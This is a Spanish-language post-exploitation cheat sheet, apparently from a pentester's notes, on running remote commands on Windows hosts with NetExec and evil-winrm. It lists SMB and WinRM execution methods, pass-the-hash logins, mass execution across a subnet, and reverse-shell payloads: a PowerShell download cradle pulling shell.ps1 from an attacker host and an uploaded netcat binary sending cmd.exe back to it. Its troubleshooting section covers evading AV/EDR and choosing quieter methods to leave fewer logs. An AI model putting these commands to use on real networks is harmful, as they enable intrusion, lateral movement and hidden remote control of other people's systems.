---
tags:
  - windows
  - active-directory
  - netexec
  - ejecucion-remota
  - post-explotacion
  - RCE
  - WinRM
  - SMB
---
## Uso

Una vez obtenidas credenciales con privilegios de administrador local, NetExec permite ejecutar comandos de forma remota en hosts Windows a través de múltiples métodos: SMB (via svcctl, wmiexec, mmcexec), WinRM y otros. Esta capacidad es central para la post-explotación, recolección de información y movimiento lateral.

Casos de uso principales:
- Ejecutar comandos arbitrarios en hosts donde se tiene admin
- Elegir el método de ejecución para evadir AV/EDR
- Ejecutar en múltiples hosts simultáneamente
- Lanzar payloads para obtener shells

---

## Cheat Sheet

```bash
# --- Ejecución via SMB ---

# Ejecutar comando (método por defecto: wmiexec)
nxc smb <IP> -u <u> -p <p> -x 'whoami'
nxc smb <IP> -u <u> -p <p> -x 'ipconfig /all'
nxc smb <IP> -u <u> -p <p> -x 'net localgroup administrators'

# Ejecutar PowerShell
nxc smb <IP> -u <u> -p <p> -X 'Get-Process'
nxc smb <IP> -u <u> -p <p> -X '$env:COMPUTERNAME'

# Elegir método de ejecución
nxc smb <IP> -u <u> -p <p> -x 'whoami' --exec-method wmiexec    # WMI (por defecto)
nxc smb <IP> -u <u> -p <p> -x 'whoami' --exec-method smbexec    # Crea servicio SMB
nxc smb <IP> -u <u> -p <p> -x 'whoami' --exec-method mmcexec    # MMC
nxc smb <IP> -u <u> -p <p> -x 'whoami' --exec-method atexec     # Task Scheduler

# --- Ejecución via WinRM ---
nxc winrm <IP> -u <u> -p <p> -x 'whoami'
nxc winrm <IP> -u <u> -p <p> -X 'Get-ChildItem C:\'

# Shell interactiva via WinRM
evil-winrm -i <IP> -u <u> -p '<p>'
evil-winrm -i <IP> -u <u> -H <hash>

# --- Ejecución en múltiples hosts ---
nxc smb <IP>/24 -u <u> -p <p> -x 'whoami' | grep -v 'STATUS'

# Desde lista de hosts
nxc smb hosts.txt -u <u> -p <p> -x 'whoami'

# --- Payloads para reverse shell ---
# Base64 PowerShell
nxc smb <IP> -u <u> -p <p> -X 'powershell -enc <BASE64_PAYLOAD>'

# Download cradle
nxc smb <IP> -u <u> -p <p> -X "IEX(New-Object Net.WebClient).DownloadString('http://<ATTACKER_IP>/shell.ps1')"

# Ejecutar binario subido previamente
nxc smb <IP> -u <u> -p <p> --put-file /tmp/nc.exe C:\\Windows\\Temp\\nc.exe
nxc smb <IP> -u <u> -p <p> -x 'C:\\Windows\\Temp\\nc.exe <ATTACKER_IP> 443 -e cmd.exe'

# --- Con Pass-the-Hash ---
nxc smb <IP> -u Administrator -H <NT_hash> -x 'whoami'
nxc winrm <IP> -u Administrator -H <NT_hash> -x 'whoami'
```

Métodos de ejecución y características:
| Método | Ruido | Logs generados | Notas |
|---|---|---|---|
| `wmiexec` | Medio | WMI logs | Por defecto, sin archivos |
| `smbexec` | Alto | System log (servicio) | Crea/elimina servicio |
| `mmcexec` | Bajo | Mínimo | Más sigiloso |
| `atexec` | Medio | Task Scheduler log | Via tareas programadas |

---

## Troubleshooting

**`STATUS_ACCESS_DENIED` en ejecución**
- Se necesita admin local (verificar `Pwn3d!` primero)
- Probar con `--local-auth` si las credenciales son locales

**El comando se ejecuta pero no devuelve output**
- Algunos métodos (smbexec) redirigen el output diferente; probar `wmiexec`
- Comandos que generan demasiado output pueden truncarse; usar `> C:\Temp\out.txt` y leer el archivo

**AV/EDR bloquea la ejecución**
- Cambiar método: `--exec-method mmcexec` es más silencioso
- Ofuscar el payload de PowerShell
- Usar WinRM en lugar de SMB si está disponible
- Considerar herramientas de evasión para el payload

**WinRM devuelve `STATUS_ACCESS_DENIED`**
- El usuario debe estar en el grupo `Remote Management Users` o ser admin
- WinRM puede no estar habilitado: habilitarlo con `nxc smb <IP> -u <u> -p <p> -M winrm -o ACTION=enable`
- Verificar puerto 5985: `nmap -p 5985 <IP>`

**`atexec` no funciona**
- Servicio Task Scheduler debe estar corriendo
- Verificar: `nxc smb <IP> -u <u> -p <p> -x 'sc query schedule'`

**Comandos lentos a través del proxy (proxychains)**
- Normal; reducir threads y evitar comandos que generan mucho output
